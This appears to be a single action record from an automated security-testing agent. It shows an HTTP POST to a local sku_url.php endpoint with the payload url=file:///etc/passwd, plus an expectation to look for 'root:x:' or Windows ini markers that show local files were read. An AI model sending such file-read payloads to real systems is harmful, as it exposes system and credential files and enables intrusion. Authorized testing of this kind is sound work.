# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; check response body for file content indicators like 'root:x:' or 'for 16-bit app support'","directly_call_identifier":"test_sku_url_lfi_file_param","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"url=file%3A%2F%2F%2Fetc%2Fpasswd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

